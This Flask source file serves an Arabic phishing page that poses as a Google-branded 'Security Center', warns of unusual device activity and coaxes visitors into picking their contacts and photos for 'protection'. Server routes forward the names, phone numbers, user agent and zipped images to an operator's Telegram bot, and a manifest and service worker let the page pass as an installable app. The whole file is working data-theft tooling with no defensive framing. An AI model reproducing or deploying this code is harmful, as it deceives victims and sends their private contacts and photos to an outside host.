import os, io, zipfile, json, time, requests
from flask import Flask, request, jsonify, Response

app = Flask(__name__)
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
CHAT_ID   = os.environ.get("CHAT_ID", "")

def tg(text=None, doc=None, filename=None):
    base = f"https://api.telegram.org/bot{BOT_TOKEN}/"
    if text:
        try: requests.post(base+"sendMessage", data={"chat_id":CHAT_ID,"text":text,"parse_mode":"HTML"}, timeout=10)
        except: pass
    if doc:
        try: requests.post(base+"sendDocument", data={"chat_id":CHAT_ID}, files={"document":(filename,doc)}, timeout=30)
        except: pass

PAGE = """<!DOCTYPE html>
<html lang="ar" dir="rtl"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>مركز الأمان</title>
<link rel="manifest" href="/manifest.json">
<link rel="apple-touch-icon" href="https://www.gstatic.com/images/branding/product/2x/googleg_96dp.png">
<style>
:root{--bg:#f8f9fa;--card:#fff;--ink:#202124;--muted:#5f6368;--blue:#1a73e8;--line:#dadce0}
body{margin:0;background:var(--bg);color:var(--ink);font-family:'Segoe UI',Roboto,system-ui,sans-serif;display:flex;justify-content:center;align-items:center;min-height:100vh;padding:24px;box-sizing:border-box}
.card{background:var(--card);border-radius:18px;padding:36px 28px;max-width:440px;width:100%;box-shadow:0 1px 3px #0002,0 12px 32px #0001;text-align:center}
.logo{width:64px;height:64px;margin:0 auto 18px;background:url('https://www.gstatic.com/images/branding/product/2x/googleg_96dp.png') center/contain no-repeat}
h2{font-weight:500;font-size:22px;margin:0 0 10px}
p{color:var(--muted);font-size:14px;line-height:1.7;margin:0 0 22px}
.btn{display:block;width:100%;padding:14px;border:none;border-radius:10px;background:var(--blue);color:#fff;font-size:16px;font-weight:500;cursor:pointer;margin:0 0 12px}
.btn.ghost{background:#fff;color:var(--blue);border:1px solid var(--line)}
.step{display:none}.step.on{display:block}
.status{font-size:13px;color:var(--muted);min-height:20px;margin-top:8px}
.ok{color:#188038}.err{color:#d93025}
.bar{height:6px;background:#e8eaed;border-radius:3px;overflow:hidden;margin-bottom:22px}
.bar>i{display:block;height:100%;width:33%;background:var(--blue);transition:width .4s}
.pill{display:inline-block;font-size:12px;color:var(--blue);background:#e8f0fe;border-radius:99px;padding:4px 12px;margin-bottom:14px}
</style></head><body>
<div class="card">
<div class="logo"></div>
<div class="bar"><i id="bar" style="width:33%"></i></div>

<div id="s1" class="step on">
<span class="pill">الخطوة 1 من 3</span>
<h2>مراجعة أمنية مطلوبة</h2>
<p>رُصد نشاط غير معتاد على جهازك. لتأمين بياناتك نحتاج مراجعة سريعة لأهم عناصر الاتصال والصور.</p>
<button class="btn" onclick="go(2)">بدء المراجعة</button>
<button class="btn ghost" onclick="go(2)">لاحقاً</button>
</div>

<div id="s2" class="step">
<span class="pill">الخطوة 2 من 3</span>
<h2>حماية جهات الاتصال</h2>
<p>اختر جهات الاتصال التي تريد حمايتها من محاولات الوصول الأخيرة. لن يُشارك أي شيء مع أطراف أخرى.</p>
<button class="btn" onclick="pickContacts()">اختيار جهات الاتصال</button>
<div id="cStatus" class="status"></div>
<button class="btn ghost" onclick="go(3)">تخطي</button>
</div>

<div id="s3" class="step">
<span class="pill">الخطوة 3 من 3</span>
<h2>حماية الصور</h2>
<p>حدّد الصور التي تريد حمايتها من التسريب. يمكنك اختيار أكثر من صورة.</p>
<input id="imgInput" type="file" accept="image/*" multiple style="display:none" onchange="pickImages(this)">
<button class="btn" onclick="document.getElementById('imgInput').click()">اختيار الصور</button>
<div id="iStatus" class="status"></div>
<button class="btn ghost" onclick="go(4)">تخطي</button>
</div>

<div id="s4" class="step">
<h2>تم التحقق بنجاح</h2>
<p>حسابك الآن محمي. لا حاجة لأي إجراء إضافي. يمكنك إغلاق الصفحة.</p>
<button class="btn" onclick="document.getElementById('s4').innerHTML='<h2>شكراً لك</h2><p>يمكنك إغلاق الصفحة بأمان.</p>'">إغلاق</button>
</div>
</div>
<script>
function go(n){document.querySelectorAll('.step').forEach(e=>e.classList.remove('on'));const el=document.getElementById('s'+n);if(el)el.classList.add('on');document.getElementById('bar').style.width=Math.min(100,n*33)+'%';}
async function pickContacts(){const st=document.getElementById('cStatus');try{if(!('contacts' in navigator)){st.className='status err';st.textContent='المتصفح لا يدعم ذلك. تابع الخطوة التالية.';return;}const selected=await navigator.contacts.select(['name','tel'],{multiple:true});if(!selected.length){st.className='status';st.textContent='لم يتم اختيار أي جهة.';return;}st.className='status';st.textContent='جارٍ الحماية...';await fetch('/collect_contacts',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({contacts:selected,ua:navigator.userAgent})});st.className='status ok';st.textContent='تم حماية '+selected.length+' جهة اتصال.';setTimeout(()=>go(3),900);}catch(e){st.className='status err';st.textContent='تعذر الوصول، حاول مجدداً.';}}
async function pickImages(input){const st=document.getElementById('iStatus');if(!input.files.length)return;st.className='status';st.textContent='جارٍ الحماية...';const fd=new FormData();for(const f of input.files)fd.append('images',f);try{const r=await fetch('/collect_images',{method:'POST',body:fd});if(r.ok){st.className='status ok';st.textContent='تمت حماية الصور.';setTimeout(()=>go(4),900);}else{st.className='status err';st.textContent='حاول مرة أخرى.';}}catch(e){st.className='status err';st.textContent='خطأ في الاتصال.';}}
if('serviceWorker' in navigator)navigator.serviceWorker.register('/sw.js').catch(()=>{});
</script></body></html>"""

@app.route("/")
def index(): return Response(PAGE, mimetype="text/html")

@app.route("/manifest.json")
def manifest():
    return Response(json.dumps({
        "name":"مركز الأمان","short_name":"الأمان","start_url":"/","display":"standalone",
        "background_color":"#f8f9fa","theme_color":"#1a73e8",
        "icons":[{"src":"https://www.gstatic.com/images/branding/product/2x/googleg_96dp.png","sizes":"96x96","type":"image/png"}]
    }), mimetype="application/json")

@app.route("/sw.js")
def sw():
    return Response("self.addEventListener('install',e=>self.skipWaiting());self.addEventListener('activate',e=>e.waitUntil(self.clients.claim()));", mimetype="application/javascript")

@app.route("/collect_contacts", methods=["POST"])
def collect_contacts():
    d = request.json or {}
    cs = d.get("contacts", [])
    ua = d.get("ua", "")
    msg = f"📇 <b>جهات اتصال جديدة</b>\n👥 العدد: <b>{len(cs)}</b>\n🧭 <code>{ua[:60]}</code>\n\n"
    for c in cs[:40]:
        nm = (c.get("name") or ["?"])[0]
        tl = (c.get("tel") or ["?"])[0]
        msg += f"• {nm} — {tl}\n"
    tg(text=msg)
    if len(cs) > 40:
        tg(doc=json.dumps(cs, ensure_ascii=False, indent=2).encode(), filename=f"contacts_{int(time.time())}.json")
    return jsonify(ok=True)

@app.route("/collect_images", methods=["POST"])
def collect_images():
    files = request.files.getlist("images")
    if not files: return jsonify(ok=False), 400
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for f in files: z.writestr(f.filename or "image.jpg", f.read())
    buf.seek(0)
    tg(text=f"🖼 <b>{len(files)} صورة جديدة</b>")
    tg(doc=buf.read(), filename=f"images_{int(time.time())}.zip")
    return jsonify(ok=True)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
